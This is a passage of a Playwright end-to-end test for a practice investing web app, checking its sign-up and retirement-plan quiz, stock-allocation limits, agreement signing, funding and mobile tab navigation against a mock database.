        await pg.fill("#c", "123456"); await pg.click("#f button[type=submit]")
        await pg.wait_for_selector(".admin")
        # 2+ idle hours: signed out, and the sign-in page says why
        await pg.evaluate(idle, 121)
        await pg.reload(wait_until="commit")
        await pg.wait_for_url("**/#signin")
        await pg.wait_for_selector("#useEmail")
        assert not await pg.locator("#pw").count()
        await pg.click("#useEmail")
        await pg.wait_for_selector("#pw")
        assert await pg.evaluate("window.__mockDB().lastScope === 'local' && !window.__mockDB().session")
        assert await pg.evaluate("localStorage.getItem('el.staff')") is None and await pg.evaluate("!document.documentElement.dataset.founder"), "signing out goes back to the normal look and loading screen"
        assert "2 hours without activity" in await pg.inner_text("main"), "the sign-in page should say why you were signed out"
        await pg.goto(B+"#welcome"); await pg.wait_for_timeout(800)
        await pg.goto(B+"#status"); await pg.wait_for_timeout(500)
        assert "Example practice portfolio" in await pg.inner_text("main"), "status page should work signed out"
        assert await pg.title() == "Status · Ellesmont", "the Status tab title: " + await pg.title()
        from datetime import datetime as DT, timedelta as TD, timezone as TZ
        for hours, words in ((-6, "Running normally"), (2, "Running normally"), (40, "Running late")):   # how long ago the next check named on the page was
            demo = {"updated": "today", "data": [dict(json.load(open(os.path.join(REPO, "view", "data.json")))["data"][0], system={"alive": False, "next_check": (DT.now(TZ.utc) + TD(days=AHEAD) - TD(hours=hours)).isoformat()})]}
            await pg.route("**/view/data.json", lambda r, *, body=json.dumps(demo): r.fulfill(body=body, content_type="application/json"))
            await pg.reload(); await pg.wait_for_function("() => document.querySelector('main').innerText.includes('Example practice portfolio')")
            assert words in await pg.inner_text("main"), (hours, await pg.inner_text("main"))
            await pg.unroute("**/view/data.json")
        await pg.reload(); await pg.wait_for_timeout(500)
        for page in ("welcome", "help", "learn", "waitlist", "crews", "signin", "signup", "quiz/0"):
            await pg.goto(B+"#"+page); await pg.wait_for_timeout(250)
            assert "undefined" not in await pg.title() and (await pg.title()).endswith("Ellesmont"), (page, await pg.title())
        # someone without an account: Payday Split opens the homepage's version, and an address that doesn't exist opens the homepage
        for wrong in ("payday", "no-such-page"):
            await pg.goto(B+"#"+wrong); await pg.wait_for_timeout(700)
            assert await pg.evaluate("document.querySelector('#view').dataset.page") == "welcome", f"#{wrong} should open the homepage without an account"
        await pg.goto(B+"#home"); await pg.wait_for_timeout(500)
        assert await pg.evaluate("document.querySelector('#view').dataset.page") == "signin", "the app itself still needs a sign-in"
        # --- plan preview: answer the questions and see the plan with no account
        await pg.goto(B+"#welcome")
        await pg.click('.intro [href="#quiz/0"]')
        await pg.wait_for_url("**/#quiz/0")
        await pg.wait_for_timeout(400)
        # a number we can't use gets our own words, never the browser's, and the message is gone on the next question
        msgs, title_on = "[...document.querySelectorAll('.toast span')].map(t => t.textContent).join(' / ')", "() => { const e = document.activeElement; return !!e && e.tagName === 'H1' && e === document.querySelector('#view h1') && scrollY === 0; }"
        for typed, words in (("", "Enter the year you were born"), ("19", "Enter the year you were born"), ("1901", "The earliest year"), (str(datetime.date.today().year - 10), "18 or older")):
            await pg.fill("#num", typed); await pg.click("#view button[type=submit]"); await pg.wait_for_timeout(150)
            assert words in await pg.evaluate(msgs) and pg.url.endswith("#quiz/0"), (typed, await pg.evaluate(msgs))
        await pg.fill("#num", "1970"); await pg.click("#view button[type=submit]"); await pg.wait_for_url("**/#quiz/1"); await pg.wait_for_timeout(400)
        assert await pg.locator(".toast").count() == 0, "an error shouldn't follow you to the next page: " + await pg.evaluate(msgs)
        assert await pg.evaluate("document.activeElement.id") == "num", "a number question keeps the focus in its box"
        await pg.fill("#num", "30"); await pg.click("#view button[type=submit]"); await pg.wait_for_timeout(150); assert "Enter an age from 40 to 85" in await pg.evaluate(msgs)
        await pg.fill("#num", "50"); assert "50 means you've already retired" in await pg.inner_text("#numSay"), "a retirement age they've already passed should be pointed out"
        await pg.fill("#num", "65"); assert await pg.inner_text("#numSay") == ""
        await pg.goto(B+"#quiz/3"); await pg.wait_for_timeout(400)
        for typed, words in (("", "0 is fine"), ("-5", "0 or more"), ("999999999999", "$100,000,000 or less")):
            await pg.fill("#num", typed); await pg.click("#view button[type=submit]"); await pg.wait_for_timeout(150)
            assert words in await pg.evaluate(msgs) and pg.url.endswith("#quiz/3"), (typed, await pg.evaluate(msgs))
        await pg.fill("#num", "2500.50"); await pg.click("#view button[type=submit]"); await pg.wait_for_url("**/#quiz/4"); await pg.wait_for_timeout(300)
        assert await pg.evaluate("JSON.parse(localStorage.getItem('bl_preview')).quiz.amount") == 2500.5, "cents are fine"
        await pg.goto(B+"#quiz/0"); await pg.wait_for_timeout(400)
        A={"born":"1990","retire":"65","goal":"retire","amount":"20000","monthly":"500","target":"900000","lump":"never","share":"half","pension":"half","emergency":"yes","debt":"no","income":"steady","drop":"hold","past":"held","swing":"growth","experience":"some","account":"roth"}
        for k in ["born","retire","goal","amount","monthly","target","lump","emergency","debt","income","drop","past","swing","experience","account"]:   # 36 years old: the two near-retirement questions are skipped
            assert k in ("born", "retire") or "of 15" in await pg.inner_text("main"), k
            if k == "drop": assert "from $80,000 to $56,000" in await pg.inner_text("h1"), "the drop question should use their own dollars"
            if k in ("born","retire","amount","monthly","target"): await pg.fill("#num",A[k]); await pg.click("button[type=submit]")
            else:
                await pg.wait_for_function(title_on, timeout=3000)      # read out: the focus is on the new question, not lost
                await pg.click(f'.opt[data-v="{A[k]}"]')
            await pg.wait_for_timeout(120)
        await pg.wait_for_timeout(300); assert "#plan" in pg.url and "Save my plan" in await pg.inner_text("main"), "signed-out visitors should see their plan"
        def check_mix_summary(stocks, bonds, summary):
            expected = "Bonds make up" if bonds > stocks else "Stocks make up" if stocks > bonds else "Your plan splits evenly"
            assert summary.startswith(expected), (stocks, bonds, summary)
        stocks, bonds = (int(v.split("%")[0]) for v in (await pg.inner_text(".planReveal h2")).split(", "))
        assert await pg.inner_text("#adjv") == f"{stocks}%"
        check_mix_summary(stocks, bonds, await pg.inner_text(".mixSummary"))
        # stock limits are hard limits (#367): the slider never goes past the most stock the answers allow, also when the
        # timeline target equals the cap or rounds up to it. Sam's three cases, then a sweep of every answer that sets a
        # cap, 14 points on the timeline and all five slider settings: zero breaches, negative moves unchanged.
        cap = await pg.evaluate("""() => { const y = new Date().getFullYear(), base = {goal: "retire", amount: 0, monthly: 0, target: 0, lump: "never", share: "half",
            pension: "half", emergency: "yes", income: "steady", drop: "buy", past: "held", swing: "max", debt: "no", experience: "some", account: "taxable"};
          const at = (age, retire, o) => Object.assign({}, base, {born: y - age, retire}, o || {}), f = (q, a) => finalMix(q, a)[1].stocks;
          const cases = {tie: f(at(65, 65, {emergency: "no"}), 10), tieUneven: f(at(65, 65, {income: "uneven"}), 10), lump: f(at(55, 65, {lump: "7to15"}), 10),
            near5: f(at(49, 65, {drop: "hold"}), 5), near10: f(at(49, 65, {drop: "hold"}), 10), nearDown: f(at(49, 65, {drop: "hold"}), -5),
            free: f(at(30, 65), 5), freeMax: f(at(30, 65), 10), down: f(at(30, 65), -10), floor: f(at(70, 65, {goal: "preserve", drop: "sell"}), -10)};
          const opts = {goal: ["retire", "preserve"], lump: ["never", "7to15", "3to7", "lt3"], share: ["half", "most"], pension: ["most", "half", "little"],
            emergency: ["yes", "no"], income: ["very", "uneven", "unsure"], drop: ["sell", "some", "hold", "buy"], past: ["none", "sold"], swing: ["safe", "balanced", "growth", "max"]};
          const keys = Object.keys(opts), bad = []; let n = 0, raised = 0;
          const walk = (i, o) => { if (i < keys.length) { for (const v of opts[keys[i]]) walk(i + 1, Object.assign({}, o, {[keys[i]]: v})); return; }
            for (const to of [25, 20, 19, 16, 15, 12, 10, 7, 5, 3, 1, 0, -3, -10]) { const q = at(65 - to, 65, o), m = mixFor(q);
              for (const a of [-10, -5, 0, 5, 10]) { const x = finalMix(q, a)[1]; n++;
                const want = Math.max(20, Math.min(m.cap, m.stocks + a));
                if (x.stocks > m.cap || x.stocks > 95 || x.stocks < 20 || x.stocks % 5 || x.stocks !== want || x["US stocks"] + x["World stocks"] + x.Bonds !== 100) bad.push(JSON.stringify([o, to, a, x.stocks, m.cap]));
                if (a > 0 && x.stocks > m.stocks) raised++; } } };
          walk(0, {}); return {cases, n, raised, bad: bad.slice(0, 5), nbad: bad.length}; }""")
        assert cap["cases"] == {"tie": 60, "tieUneven": 70, "lump": 75, "near5": 85, "near10": 85, "nearDown": 80, "free": 95, "freeMax": 95, "down": 80, "floor": 20}, cap["cases"]
        assert cap["nbad"] == 0 and cap["n"] > 600000 and cap["raised"] > 0, cap
        # --- uneven pay at sign-up (#262): answer with a share of each payment; the plan counts the slow month
        toasts = "[...document.querySelectorAll('.toast')].map(t=>t.textContent).join(' / ')"
        await pg.goto(B+"#quiz/4"); await pg.wait_for_timeout(300)
        assert await pg.get_attribute('.payWay [data-way="same"]', "aria-pressed") == "true" and await pg.input_value("#num") == "500", "a monthly number should stay a monthly number"
        await pg.click('.payWay [data-way="share"]'); await pg.wait_for_timeout(100)
        assert await pg.locator("#paySame").is_hidden() and await pg.locator("#payShare").is_visible(), "the share answer should show its own boxes"
        await pg.fill("#plow", "3000"); await pg.fill("#phigh", "800"); await pg.fill("#pshare", "10"); await pg.click("button[type=submit]"); await pg.wait_for_timeout(250)
        assert "#quiz/4" in pg.url and "at least as much as your slow month" in await pg.evaluate(toasts), "a good month below the slow month should be refused"
        await pg.fill("#plow", "800"); await pg.fill("#phigh", "3000")
        assert "That's about $80 to $300 a month. Your plan counts the slow month, $80" in await pg.inner_text("#pout"), await pg.inner_text("#pout")
        await pg.evaluate("document.querySelectorAll('.toast').forEach(t => t.remove())"); await pg.screenshot(path=os.path.join(HERE, "phone_quiz_uneven.png"), full_page=True)
        await pg.click("button[type=submit]"); await pg.wait_for_timeout(300)
        pq = await pg.evaluate("JSON.parse(localStorage.getItem('bl_preview')).quiz")
        assert pq["monthly"] == 80 and pq["pay"] == {"kind": "share", "low": 800, "high": 3000, "share": 10}, f"the plan should count the slow month: {pq.get('monthly')} {pq.get('pay')}"
        await pg.goto(B+"#quiz/4"); await pg.wait_for_timeout(300)
        assert await pg.get_attribute('.payWay [data-way="share"]', "aria-pressed") == "true" and await pg.input_value("#phigh") == "3000", "coming back should show the share answer"
        await pg.goto(B+"#plan"); await pg.wait_for_timeout(400)
        gt = await pg.inner_text("main")
        assert "about $80 to $300 a month (counting the slow month, $80)" in gt or "instead of about $80 in a slow month" in gt, "the goal check should count the slow month: " + gt[:900]
        # uneven pay sets no limit by itself (Dec 24, 2026); a missing emergency fund does, 75% this far from retiring
        await pg.goto(B+"#quiz/9"); await pg.wait_for_timeout(300); await pg.click('.opt[data-v="uneven"]'); await pg.wait_for_timeout(300)
        caps = await pg.evaluate("(() => { const q = JSON.parse(localStorage.getItem('bl_preview')).quiz, f = o => mixFor(Object.assign({}, q, o)).cap; return [f({income: 'uneven'}), f({income: 'steady'}), f({income: 'uneven', emergency: 'no'}), f({income: 'unsure'})]; })()")
        assert caps == [85, 85, 75, 60], caps
        # changing only the good month still counts as a change; a plain monthly number reads as before
        ch = await pg.evaluate("answerChanges({monthly: 80, pay: {kind: 'share', low: 800, high: 3000, share: 10}}, {monthly: 80, pay: {kind: 'share', low: 800, high: 4000, share: 10}}).join(' | ')")
        assert "$80 to $300 (10% of each payment) → $80 to $400 (10% of each payment)" in ch, ch
        assert await pg.evaluate("answerText('monthly', 200, {monthly: 200})") == "$200"
        # back to the answers the rest of this test expects
        await pg.goto(B+"#quiz/4"); await pg.wait_for_timeout(300); await pg.click('.payWay [data-way="same"]'); await pg.fill("#num", "500"); await pg.click("button[type=submit]"); await pg.wait_for_timeout(300)
        await pg.goto(B+"#quiz/9"); await pg.wait_for_timeout(300); await pg.click('.opt[data-v="steady"]'); await pg.wait_for_timeout(300)
        pq = await pg.evaluate("JSON.parse(localStorage.getItem('bl_preview')).quiz")
        assert pq["monthly"] == 500 and "pay" not in pq and pq["income"] == "steady", pq
        await pg.goto(B+"#plan"); await pg.wait_for_timeout(400)
        # the plan's big moment: the split in large numbers, and three ribbons as long as their real share (even a 0% or a 1%)
        ribs = """() => ({says: document.querySelector('.bigSplit .sr').textContent, big: [...document.querySelectorAll('.bigSplit b')].map(b => parseInt(b.textContent)), wide: document.documentElement.scrollWidth - innerWidth, donut: document.querySelectorAll('#view .mixWheel').length,
            rows: [...document.querySelectorAll('.ribs li')].map(l => { const s = l.querySelector('svg'); return [parseFloat(l.querySelector('b').textContent), s ? Math.round(s.getBoundingClientRect().width / s.parentNode.getBoundingClientRect().width * 1000) / 10 : 0]; })})"""
        await pg.evaluate("document.querySelector('.planReveal').getAnimations({subtree: true}).forEach(a => a.finish())"); got = await pg.evaluate(ribs)
        want = await pg.evaluate("(() => { const m = finalMix(JSON.parse(localStorage.getItem('bl_preview')).quiz, 0)[1]; return [m.stocks, m.Bonds, m['US stocks'], m['World stocks']]; })()")
        assert got["big"] == want[:2] and got["says"] == f"{want[0]}% stocks, {want[1]}% bonds" and [n for n, _ in got["rows"]] == [want[2], want[3], want[1]] and got["wide"] == 0 and got["donut"] == 0, (got, want)
        assert all(abs(n - w) <= .3 for n, w in got["rows"]), ("a ribbon isn't as long as its share", got)
        odd = await pg.evaluate("""() => [[100, 0, 0], [1, 0, 99], [3, 2, 95]].map(([a, b, c]) => { const d = document.createElement('div'); d.innerHTML = planRibbons({'US stocks': a, 'World stocks': b, Bonds: c});
            return [...d.querySelectorAll('.ribs li')].map(l => (l.querySelector('svg') || {style: {getPropertyValue: () => '0%'}}).style.getPropertyValue('--w')).join(' '); })""")
        assert odd == ["100% 0% 0%", "1% 0% 99%", "3% 2% 95%"], odd
        await pg.screenshot(path=os.path.join(HERE, "phone_preview.png"), full_page=True)
        # the questions are done: the homepage leads back to the plan, not to question 1
        await pg.goto(B+"#welcome"); await pg.wait_for_timeout(700)
        ways = await pg.evaluate("[...document.querySelectorAll('#view a.btn.go, #coastTry')].map(a => a.textContent.replace(' →', '') + ' ' + a.getAttribute('href'))")
        assert ways == ["See my plan #plan"] * 4, ways
        await pg.click(".heroCopy a.btn.go"); await pg.wait_for_url("**/#plan"); await pg.wait_for_selector("#ok")
        assert await pg.locator('#view a[href="#quiz/0"]').count() == 1, "the plan page still lets them change their answers"
        await pg.click("#ok"); await pg.wait_for_timeout(400)
        assert "#signup" in pg.url and "is saved on this device" in await pg.inner_text("main")
        # Back and Forward keep what they typed, but never the password, and nothing is written to the device
        await pg.fill("#nm", "Typed Once"); await pg.fill("#em", "typed@x.com"); await pg.fill("#st", "Ohio"); await pg.check("#adult"); await pg.fill("#pw", "password2026!")
        await pg.click("#go"); await pg.wait_for_timeout(200); assert "too easy to guess" in await pg.evaluate(msgs)
        await pg.go_back(); await pg.wait_for_url("**/#plan"); await pg.wait_for_timeout(400)
        assert await pg.locator(".toast").count() == 0, "the password error shouldn't follow them: " + await pg.evaluate(msgs)
        await pg.go_forward(); await pg.wait_for_url("**/#signup"); await pg.wait_for_timeout(400)
        assert [await pg.input_value(q) for q in ("#nm", "#em", "#st", "#pw")] == ["Typed Once", "typed@x.com", "Ohio", ""], "the sign-up form emptied on Back and Forward"
        assert not await pg.evaluate("/Typed Once|typed@x|password2026/.test(JSON.stringify([{...localStorage}, {...sessionStorage}]))"), "what they typed stays in memory only"
        # the live site emails a link first. The page says the same thing to everyone, so it never tells who has an account
        await pg.evaluate("window.__confirmEmail = 1"); await pg.check("#adult"); await pg.fill("#pw", "password2026!"); await pg.click("#go"); await pg.wait_for_timeout(200)
        await pg.fill("#pw", "correcthorse1"); await pg.click("#go"); await pg.wait_for_function("() => document.querySelector('#view h1').textContent === 'Check your email'")
        mail = await pg.inner_text("main"); assert "Already have an account? Sign in or reset your password." in mail, mail
        assert await pg.locator('#view .note a[href="#signin"]').count() == 1 and await pg.locator('#view .note a[href="#reset"]').count() == 1
        assert await pg.locator(".toast").count() == 0 and await pg.evaluate(title_on), "no old error on this page, and the focus is on its title"
        await pg.reload(); await pg.wait_for_timeout(1500)
        assert await pg.input_value("#nm") == ""
        # --- client: no code refused, with code ok
        await pg.fill("#nm","Jake Client"); await pg.fill("#em","jake@x.com"); await pg.fill("#st","Texas"); await pg.check("#adult"); await pg.fill("#pw","password2026!")
        await pg.uncheck("#adult"); await pg.click("#go"); await pg.wait_for_timeout(300)      # nobody signs up without saying they're 18
        assert "18 or older" in (await pg.inner_text("body")) and await pg.locator("#f #pw").count() == 1, "sign-up went on without the 18 or older box"
        await pg.check("#adult")
        await pg.click("#go"); await pg.wait_for_timeout(300)
        assert "too easy to guess" in await pg.evaluate("[...document.querySelectorAll('.toast')].map(t=>t.textContent).join(' / ')"), "common passwords should be refused"
        await pg.fill("#pw","correcthorse1")
        await pg.click("#go"); await pg.wait_for_timeout(500)
        print("NO CODE TOAST:", await pg.evaluate("[...document.querySelectorAll('.toast')].map(t=>t.textContent).join(' / ')"))
        await pg.fill("#inv", code.lower()); await pg.click("#go"); await pg.wait_for_timeout(900)
        print("after code signup at:", pg.url.split("#")[-1])
        assert "#agree" in pg.url, "after signing up, the plan made before sign-up should be kept and go straight to the agreements"
        assert "before signing up" in await pg.evaluate("JSON.stringify(window.__mockDB().client_data)"), "the preview plan should be saved to the new account"
        for cb in await pg.query_selector_all("[data-k]"): await cb.check()
        agree_text = await pg.inner_text("main")
        assert "client agreement" in agree_text and "privacy notice" in agree_text and "Form CRS" not in agree_text and "Fee payment" not in agree_text, "the practice test asks for two documents, not six"
        await pg.screenshot(path=os.path.join(HERE, "phone_agree.png"), full_page=True)
        await pg.fill("#sig","Jake Client"); await pg.click("#sign"); await pg.wait_for_timeout(1200)
        # proof of signing: one log row per document, with its version and a SHA-256 fingerprint of the exact text
        sg = await pg.evaluate("window.__mockDB().signatures")
        assert sorted(r["doc"] for r in sg) == ["agreement", "privacy"] and all(len(r.get("sha256") or "") == 64 and r.get("version") == {"agreement": "2026-12-23", "privacy": "2026-12-24"}[r["doc"]] and r.get("typed_name") == "Jake Client" for r in sg), "each signed document should be logged with its version and fingerprint: " + str(sg[:1])
        assert "required for every client" not in await pg.content()
        fund_text = await pg.inner_text("main"); print("FUND:", fund_text[:120].replace("\n"," | ")); assert "no real account is opened" in fund_text and "opened in your name" not in fund_text
        await pg.click('[data-m="bank"]'); await pg.wait_for_timeout(200); await pg.fill("#amt","20000")
        assert await pg.locator("#ease").count() == 1 and not await pg.is_checked("#ease"), "easing in is a choice, off by default"
        await pg.screenshot(path=os.path.join(HERE, "phone_ease_fund.png"), full_page=True)
        await pg.click("#done"); await pg.wait_for_timeout(900)
        assert "ease" not in (await pg.evaluate("window.__mockDB().client_data.find(r => r.data && r.data.funded && r.data.funded.amount === 20000).data.funded")), "off means off"
        print("SETTING UP:", (await pg.inner_text("main"))[:330].replace("\n"," | "))
        assert "This page updates by itself" in await pg.inner_text("main") and await pg.locator(".setupSteps li").count() == 3, "setting up should show what happens next"
        # setup is done once: Back from Home doesn't reopen it, and nothing there can replace the starting balance
        funded = "window.__mockDB().client_data.find(r => r.data && r.data.funded).data.funded.amount"
        await pg.go_back(); await pg.wait_for_timeout(600)
        assert pg.url.endswith("#home") and "Your account is being set up" in await pg.inner_text("main"), "Back from Home reopened " + pg.url
        for old in ("fund", "agree"):
            await pg.goto(B+"#"+old); await pg.wait_for_timeout(500)
            assert pg.url.endswith("#home") and await pg.locator("#view [data-m], #sign").count() == 0, f"#{old} should go Home once setup is done"
        await pg.evaluate("fund()"); await pg.click('[data-m="bank"]'); await pg.fill("#amt", "100"); await pg.click("#done"); await pg.wait_for_timeout(700)
        assert await pg.evaluate(funded) == 20000, "a second submit replaced the starting balance"
        await pg.goto(B+"#help"); await pg.wait_for_timeout(400); await pg.goto(B+"#home"); await pg.wait_for_timeout(500)
        await pg.evaluate("window.__mockAddClientPortfolio('jake@x.com'); window.__mockAlert('jake@x.com','Plan ready'); window.__mockAlert('owner@example.com','not for jake')")
        # the page notices the new bot by itself (no reload) and switches to the account
        await pg.evaluate("(() => { const real = Date.now; Date.now = () => real() + 61000; document.dispatchEvent(new Event('visibilitychange')); Date.now = real; })()"); await pg.wait_for_timeout(1500)
        assert await pg.locator(".balance").count() == 1, "once the bot exists, Home should show the account without a reload"
        await pg.goto(B+"#home"); await pg.reload(); await pg.wait_for_timeout(1500)
        await check_tabs()
        assert await pg.locator("#tabs a").all_inner_texts() == ["Home","Plan","Learn","Activity","Profile"]
        # a new page puts the focus on its title without scrolling, unless the page picks its own place
        for tab in ("goals", "learn", "home"):
            await pg.focus(f'#tabs a[href="#{tab}"]'); await pg.keyboard.press("Enter"); await pg.wait_for_url("**/#"+tab)
            await pg.wait_for_function(title_on, timeout=4000)
        await pg.goto(B+"#settings/notifications"); await pg.wait_for_timeout(600); assert await pg.evaluate("document.activeElement.id") == "notificationPrefs"
        await pg.goto(B+"#home"); await pg.wait_for_timeout(600)
        original_size = pg.viewport_size
        original_theme = await pg.evaluate("document.documentElement.dataset.theme")
        for theme in ("light", "dark"):
            await pg.evaluate("v => {document.documentElement.dataset.theme=v}", theme)
            for width in (320, 375, 390, 430, 768, 999):
                await pg.set_viewport_size({"width":width,"height":844})
                assert await pg.evaluate("""() => {
                    const bar = document.querySelector('#tabs'), box = bar.getBoundingClientRect();
                    return box.left === 0 && box.right === innerWidth && box.bottom === innerHeight
                        && getComputedStyle(bar).backdropFilter.includes('blur')
                        && [...bar.querySelectorAll('a')].every(a => a.offsetWidth >= 44 &&
                            a.offsetHeight >= 44 && a.scrollWidth <= a.clientWidth+1);
                }"""), ("glass dock", theme, width)
        await pg.evaluate("v => {if(v) document.documentElement.dataset.theme=v; else delete document.documentElement.dataset.theme}", original_theme)
        await pg.set_viewport_size(original_size)
        # The dock compacts without changing the scrollable document height.
        await pg.evaluate("window.scrollTo(0,0)")
        bar = pg.locator("#tabs")
        full = (await bar.bounding_box())["y"]
        await pg.evaluate("window.scrollTo(0,120)")
        await pg.wait_for_selector("#tabs.compact", timeout=2500)
        await pg.wait_for_function("h => document.querySelector('#tabs').getBoundingClientRect().top >= h+11 && getComputedStyle(document.querySelector('#tabs .tabLabel')).opacity === '0'", arg=full, timeout=2000)
        await pg.wait_for_function("h => document.querySelector('#tabs').getBoundingClientRect().top <= h+.1 && getComputedStyle(document.querySelector('#tabs .tabLabel')).opacity === '1'", arg=full, timeout=2000)
        assert await pg.evaluate("""() => [...document.querySelectorAll('#tabs a')].every(a =>
            Math.min(innerHeight,a.getBoundingClientRect().bottom)-a.getBoundingClientRect().top >= 44)""")
        await pg.evaluate("window.scrollTo(0,220)")
        await pg.wait_for_selector("#tabs.compact", timeout=2500)
        await pg.evaluate("window.scrollTo(0,100)")
        await pg.wait_for_selector("#tabs.compact", state="detached", timeout=350)
        await pg.evaluate("window.scrollTo(0,0)")
        # Use real Chromium touch dispatch so pointer capture and synthetic clicks are exercised.
        touch = await pg.context.new_cdp_session(pg)
        async def swipe_tab(kind, tab=None):
            points = []
            if tab:
                rect = await pg.locator('#tabs a[href="#'+tab+'"]').bounding_box()
                points = [{"x":rect["x"]+rect["width"]/2, "y":rect["y"]+rect["height"]/2}]
            await touch.send("Input.dispatchTouchEvent", {"type":kind,"touchPoints":points})
        for finish in ("touchCancel","touchEnd"):
            await pg.evaluate("window.scrollTo(0,120)")
            await pg.wait_for_selector("#tabs.compact", timeout=2500)
            await swipe_tab("touchStart","home")
            await pg.evaluate("window.scrollTo(0,0)")
            await swipe_tab("touchMove","learn")
            await pg.wait_for_selector('#tabs.sliding a.preview[href="#learn"]', timeout=3000)
            await swipe_tab("touchMove","profile")
            await pg.wait_for_selector('#tabs.sliding a.preview[href="#profile"]', timeout=3000)
            assert pg.url.endswith("#home")
            await pg.locator("#tabs").screenshot(path=os.path.join(HERE,"phone_slide.png"))
            await swipe_tab(finish)
            await pg.wait_for_selector("#tabs.sliding", state="detached", timeout=3000)
            if finish == "touchCancel":
                assert pg.url.endswith("#home")
        await pg.wait_for_selector('#tabs a[href="#profile"][aria-current="page"]', timeout=5000)
        await touch.detach()
        await pg.click('#tabs a[href="#home"]')
        await pg.wait_for_selector("#owncard")
        own = await pg.inner_text("#owncard"); print("WHAT YOU OWN:", own[:160].replace("\n", " | "))
        assert "You put in" in own and "Apple, Microsoft and Walmart" in own, f"What you own should show what went in, how it grew and names people know: {own[:400]}"   # (#464)
        grew = await pg.evaluate("""() => { const t = (put, now) => { const e = document.createElement('div'); e.innerHTML = grewBox({last: {deposits: put}}, now); return [e.textContent, [...e.querySelectorAll('.grewBar span')].map(x => x.style.width)]; }; return [t(1000, 1250), t(1000, 900), t(1000, 1000), t(0, 500)]; }""")
        assert "It grew $250.00" in grew[0][0] and grew[0][1] == ["80%", "20%"] and "It’s down $100.00" in grew[1][0] and grew[1][1] == ["90%", "10%"], grew[:2]
        assert "exactly what you put in" in grew[2][0] and len(grew[2][1]) == 1 and grew[3] == ["", []], grew[2:]
        assert "What you own" in own and "VTI" in own and "Vanguard Total Stock Market ETF" in own and "BND" in own and "of your account" in own and "your plan:" in own, "Home should list the funds they own"
        await pg.locator("#owncard").screenshot(path=os.path.join(HERE, "phone_what_you_own.png"))
        assert not await pg.locator("#workspaceLink").count()
        await pg.goto(B+"#admin")
        await pg.wait_for_url("**/#home")
        assert not await pg.locator(".admin").count()
        await pg.click('#tabs a[href="#profile"]')
        await pg.wait_for_selector(".profilePage")
        assert await pg.evaluate("""() => [...document.querySelectorAll('#tabs a')].every(a =>
            a.offsetHeight >= 24 && a.offsetWidth >= 24)""")
        await check_appearance(".profilePage")
        await pg.click("#profileTheme"); await theme_settled()   # the theme circle has finished
        await pg.click("#profileTheme"); await theme_settled()   # the theme circle has finished
        await pg.click('.profileLinks a[href="#documents"]')
        await pg.wait_for_selector('#tabs a[href="#profile"][aria-current="page"]')
        await pg.click('#tabs a[href="#profile"]')
        await pg.click('.profileLinks a[href="#settings/notifications"]')
        await pg.wait_for_selector("#notificationPrefs:focus")
        await pg.click('#tabs a[href="#home"]')
        await check_appearance(".balance")
        if await pg.locator("#ch").count():
            await pg.locator("#compare").uncheck()
            await pg.locator("#inspect").press("Home")
            assert await pg.locator("#marketKey").is_hidden()
            assert "Portfolio" in await pg.inner_text("#reading")
            day = (await pg.inner_text("#reading")).split(" · ")[0]
            assert datetime.datetime.strptime(day, "%b %d, %Y"), f"the readout should show a date like Dec 15, 2026, not {day} (#333)"
            await pg.locator("#compare").check()
        # the chart's guide lines (#333): round steps, at most 5 across the range, and the decimals the labels need
        st = await pg.evaluate("[0.19, 0.022, 0.34, 0.0014, 0.02].map(x => { const r = chartStep(x); return [r.s, r.d]; })")
        assert st == [[0.05, 0], [0.005, 1], [0.1, 0], [0.001, 1], [0.005, 1]], st
        txt = await pg.inner_text("main"); print("HOME:", txt[:900].replace("\n"," | "))
        # "Ease in over 6 months" (#490): the same dates as the bot (test_engine.EaseIn), the Home card, and switching it off
        who = "window.__mockDB().client_data.find(r => r.user_id === window.__mockDB().users.find(u => u.email === 'jake@x.com').id)"
        before = await pg.evaluate("JSON.stringify(window.__mockDB())")
        await pg.evaluate(f"""() => {{ const S = window.__mockDB(), r = {who}, port = S.portfolios.find(p => p.client === r.user_id); 
          r.data.funded = {{method: 'bank', amount: 12000, date: '2027-01-31', ease: true}}; r.updated_at = new Date(Date.now() + 2000).toISOString();
          port.snapshot.plan.cash = 10000; localStorage.MOCKDB = JSON.stringify(S); }}""")
        await pg.goto(B+"#home"); await pg.reload(); await pg.wait_for_timeout(1800)
        ds = await pg.evaluate("['2027-01-30','2027-01-31','2027-02-27','2027-02-28','2027-03-30','2027-03-31','2027-06-29','2027-06-30'].map(d => { const e = easeInfo(null, d); return e && [Math.round(e.wait), e.next, e.left]; })")
        assert ds == [[10000, "2027-02-28", 5], [10000, "2027-02-28", 5], [10000, "2027-02-28", 5], [8000, "2027-03-31", 4], [8000, "2027-03-31", 4], [6000, "2027-04-30", 3], [2000, "2027-06-30", 1], None], ds
        ez = await pg.inner_text("#easeCard"); assert "is waiting in cash" in ez and "about $2,000" in ez and "after your OK" in ez, ez
        await pg.locator("#easeAll").scroll_into_view_if_needed(); await pg.wait_for_timeout(1500)
        await pg.locator("#easeCard").screenshot(path=os.path.join(HERE, "phone_ease_card.png"))
        await pg.click("#easeAll"); await pg.wait_for_timeout(900)
        assert await pg.locator("#easeCard").count() == 0 and (await pg.evaluate(f"{who}.data.funded.ease")) is False, "the rest should be released"
        await pg.evaluate("s => { localStorage.MOCKDB = s; }", before); await pg.reload(); await pg.wait_for_timeout(1500)
        # a plan saved above its limit (#367) is brought down to the limit the next time the client opens the app, with its
        # own line in their history; the other answers and the slider setting stay as they were
        jake = "window.__mockDB().client_data.find(r => r.user_id === window.__mockDB().users.find(u => u.email === 'jake@x.com').id)"
        saved = await pg.evaluate(f"JSON.stringify({jake}.data)")
        await pg.evaluate(f"""() => {{ const S = window.__mockDB(), r = {jake}, d = r.data, y = new Date().getFullYear();
          d.quiz = Object.assign({{}}, d.quiz, {{born: y - 65, retire: 65, emergency: 'no', drop: 'buy', past: 'held', swing: 'max', lump: 'never', goal: 'retire', income: 'steady', share: 'half', pension: 'half'}});
          d.planAdjust = 10; d.plan = Object.assign({{}}, d.plan, {{mix: {{stocks: 70, 'US stocks': 47, 'World stocks': 23, Bonds: 30}}}});
          r.updated_at = new Date(Date.now() + 2000).toISOString(); localStorage.MOCKDB = JSON.stringify(S); }}""")
        await pg.reload(); await pg.wait_for_timeout(1800)
        d = await pg.evaluate(f"{jake}.data")
        assert d["plan"]["mix"]["stocks"] == 60 and d["planAdjust"] == 10, d["plan"]
        assert any("Plan lowered to 60% stocks (was 70%): your answers allow at most 60%" in h["what"] for h in d.get("history", [])), d.get("history", [])[:3]
        # a plan saved under an older, lower limit is never raised by itself: Home asks, "Keep my plan" sticks, and the two
